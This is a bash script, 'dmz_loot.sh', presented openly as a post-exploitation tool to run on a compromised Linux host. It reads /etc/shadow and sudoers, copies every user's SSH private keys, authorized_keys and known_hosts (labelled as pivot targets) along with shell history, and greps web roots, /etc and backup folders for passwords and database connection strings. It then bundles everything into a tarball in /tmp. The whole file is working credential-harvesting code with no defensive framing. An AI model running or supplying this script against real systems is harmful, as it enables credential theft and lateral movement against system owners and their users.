#!/usr/bin/env bash
#
# dmz_loot.sh - Linux DMZ foothold loot script
# Usage: bash dmz_loot.sh
#
# Drop this on a compromised Linux host and run (preferably as root).
# It will:
#   - Collect system + network context
#   - Harvest users, cron, services
#   - Loot SSH keys and history
#   - Search configs for creds
#   - Package everything into a tarball in /tmp
#

set -u  # don't use -e, we want best-effort

# ------------------ Setup ------------------

TS="$(date +%F_%H-%M-%S)"
HOST="$(hostname 2>/dev/null || echo unknown)"
LOOT_DIR="/tmp/dmz_loot_${HOST}_${TS}"

mkdir -p "$LOOT_DIR"

log() {
    echo "[$(date +%T)] $*" | tee -a "$LOOT_DIR/loot.log"
}

log "=== DMZ loot script starting on $HOST at $TS ==="
log "Loot directory: $LOOT_DIR"

# ------------------ 1. System / Network context ------------------

log "[*] Collecting basic system and network info"

{
    echo "===== uname -a ====="
    uname -a 2>&1

    echo -e "\n===== /etc/os-release ====="
    [ -f /etc/os-release ] && cat /etc/os-release 2>&1

    echo -e "\n===== id ====="
    id 2>&1

    echo -e "\n===== hostnamectl ====="
    command -v hostnamectl >/dev/null 2>&1 && hostnamectl 2>&1 || echo "hostnamectl not available"

    echo -e "\n===== ip addr ====="
    ip addr 2>&1 || ifconfig 2>&1

    echo -e "\n===== ip route ====="
    ip route 2>&1 || route -n 2>&1

    echo -e "\n===== resolv.conf ====="
    [ -f /etc/resolv.conf ] && cat /etc/resolv.conf 2>&1

    echo -e "\n===== listening ports (ss) ====="
    ss -tunlp 2>&1 || netstat -tunlp 2>&1

    echo -e "\n===== env ====="
    env 2>&1

} > "$LOOT_DIR/system_network.txt"

# ------------------ 2. Users / Auth / Cron ------------------

log "[*] Collecting users, sudoers, cron, services"

{
    echo "===== /etc/passwd ====="
    cat /etc/passwd 2>&1

    echo -e "\n===== /etc/shadow (if readable) ====="
    if [ -r /etc/shadow ]; then
        cat /etc/shadow 2>&1
    else
        echo "No read access to /etc/shadow"
    fi

    echo -e "\n===== /etc/sudoers ====="
    [ -f /etc/sudoers ] && cat /etc/sudoers 2>&1

    echo -e "\n===== /etc/sudoers.d ====="
    [ -d /etc/sudoers.d ] && ls -l /etc/sudoers.d 2>&1

    echo -e "\n===== /etc/group ====="
    cat /etc/group 2>&1

    echo -e "\n===== crontab -l ====="
    crontab -l 2>&1 || echo "No user crontab"

    echo -e "\n===== /etc/crontab ====="
    [ -f /etc/crontab ] && cat /etc/crontab 2>&1

    echo -e "\n===== /etc/cron.* ====="
    for d in /etc/cron.hourly /etc/cron.daily /etc/cron.weekly /etc/cron.monthly; do
        [ -d "$d" ] && { echo -e "\n--- $d ---"; ls -l "$d"; }
    done

    echo -e "\n===== systemd services (if available) ====="
    command -v systemctl >/dev/null 2>&1 && systemctl list-units --type=service --all 2>&1 || echo "systemctl not available"

} > "$LOOT_DIR/users_auth_cron.txt"

# ------------------ 3. Processes & connections ------------------

log "[*] Collecting process and connection info"

{
    echo "===== ps aux ====="
    ps aux 2>&1

    echo -e "\n===== lsof -i (if available) ====="
    command -v lsof >/dev/null 2>&1 && lsof -i 2>&1 || echo "lsof not available"

} > "$LOOT_DIR/processes_connections.txt"

# ------------------ 4. SSH keys & history ------------------

log "[*] Looting SSH keys and history files"

SSH_LOOT_DIR="$LOOT_DIR/ssh"
HIST_LOOT_DIR="$LOOT_DIR/history"
mkdir -p "$SSH_LOOT_DIR" "$HIST_LOOT_DIR"

# Root SSH + history
[ -d /root/.ssh ] && cp -R /root/.ssh "$SSH_LOOT_DIR/root_ssh" 2>/dev/null
for h in /root/.*history; do
    [ -f "$h" ] && cp "$h" "$HIST_LOOT_DIR/" 2>/dev/null
done

# Per-user SSH + history
for home in /home/*; do
    [ -d "$home" ] || continue
    user="$(basename "$home")"

    # SSH
    if [ -d "$home/.ssh" ]; then
        mkdir -p "$SSH_LOOT_DIR/$user"
        cp -R "$home/.ssh" "$SSH_LOOT_DIR/$user/" 2>/dev/null
    fi

    # History
    for h in "$home"/.*history; do
        [ -f "$h" ] && cp "$h" "$HIST_LOOT_DIR/${user}_$(basename "$h")" 2>/dev/null
    done
done

# ------------------ 5. Web roots / app configs ------------------

log "[*] Searching typical web/app directories for configs and potential creds"

WEB_LOOT_DIR="$LOOT_DIR/web_configs"
mkdir -p "$WEB_LOOT_DIR"

CANDIDATE_DIRS=(
    "/var/www"
    "/srv"
    "/opt"
    "/usr/local"
    "/data"
    "/app"
)

for d in "${CANDIDATE_DIRS[@]}"; do
    [ -d "$d" ] || continue
    log "[-] Scanning $d for interesting files"

    # Copy directory listings
    find "$d" -maxdepth 4 -type f 2>/dev/null | head -n 5000 > "$WEB_LOOT_DIR/$(echo "$d" | tr '/' '_')_files.txt"

    # Grep for passwords / connection strings
    grep -RinE 'password|passwd|pwd|user=|username=|auth=|connection string|conn_str|db_user|db_pass|dsn=' \
        "$d" \
        --include="*.php" \
        --include="*.conf" \
        --include="*.config" \
        --include="*.ini" \
        --include="*.env" \
        --include="*.xml" \
        --include="*.json" \
        --include="*.yml" \
        --include="*.yaml" \
        2>/dev/null \
        > "$WEB_LOOT_DIR/$(echo "$d" | tr '/' '_')_grep_creds.txt"
done

# ------------------ 6. Generic config sweep (/etc + others) ------------------

log "[*] Sweeping /etc and other dirs for potential credentials"

CONF_LOOT_DIR="$LOOT_DIR/config_sweep"
mkdir -p "$CONF_LOOT_DIR"

# /etc configs
grep -RinE 'password|passwd|pwd|user=|username=|auth=|db_user|db_pass|dsn=' \
    /etc \
    --include="*.conf" \
    --include="*.ini" \
    --include="*.xml" \
    --include="*.yml" \
    --include="*.yaml" \
    --include="*.json" \
    2>/dev/null \
    > "$CONF_LOOT_DIR/etc_grep_creds.txt"

# Known application config locations (add more as you encounter them)
for d in /var/lib /var/backups /backup /backups; do
    [ -d "$d" ] || continue
    grep -RinE 'password|passwd|pwd|user=|username=|auth=|db_user|db_pass|dsn=' \
        "$d" \
        --include="*.conf" \
        --include="*.ini" \
        --include="*.xml" \
        --include="*.yml" \
        --include="*.yaml" \
        --include="*.json" \
        2>/dev/null \
        > "$CONF_LOOT_DIR/$(echo "$d" | tr '/' '_')_grep_creds.txt"
done

# ------------------ 7. DB-related configs ------------------

log "[*] Looking for database connection strings"

DB_LOOT_DIR="$LOOT_DIR/db_configs"
mkdir -p "$DB_LOOT_DIR"

grep -RinE 'mysql:host=|pgsql:host=|jdbc:|Server=.*;Database=|Data Source=' \
    /etc /var /opt /srv /app /data /var/www \
    --include="*.conf" \
    --include="*.ini" \
    --include="*.xml" \
    --include="*.php" \
    --include="*.config" \
    --include="*.env" \
    2>/dev/null \
    > "$DB_LOOT_DIR/db_grep_strings.txt"

# ------------------ 8. SSH known_hosts and authorized_keys ------------------

log "[*] Collecting SSH known_hosts and authorized_keys for potential pivot targets"

SSH_META_DIR="$LOOT_DIR/ssh_meta"
mkdir -p "$SSH_META_DIR"

for home in /root /home/*; do
    [ -d "$home" ] || continue
    user="$(basename "$home")"

    [ -f "$home/.ssh/known_hosts" ] && \
        cp "$home/.ssh/known_hosts" "$SSH_META_DIR/${user}_known_hosts" 2>/dev/null

    [ -f "$home/.ssh/authorized_keys" ] && \
        cp "$home/.ssh/authorized_keys" "$SSH_META_DIR/${user}_authorized_keys" 2>/dev/null
done

# ------------------ 9. Pack results ------------------

log "[*] Packing loot into tar.gz archive"

ARCHIVE="/tmp/dmz_loot_${HOST}_${TS}.tar.gz"
tar -czf "$ARCHIVE" -C "$(dirname "$LOOT_DIR")" "$(basename "$LOOT_DIR")" 2>/dev/null

log "[+] Done. Loot archive: $ARCHIVE"
echo "$ARCHIVE"
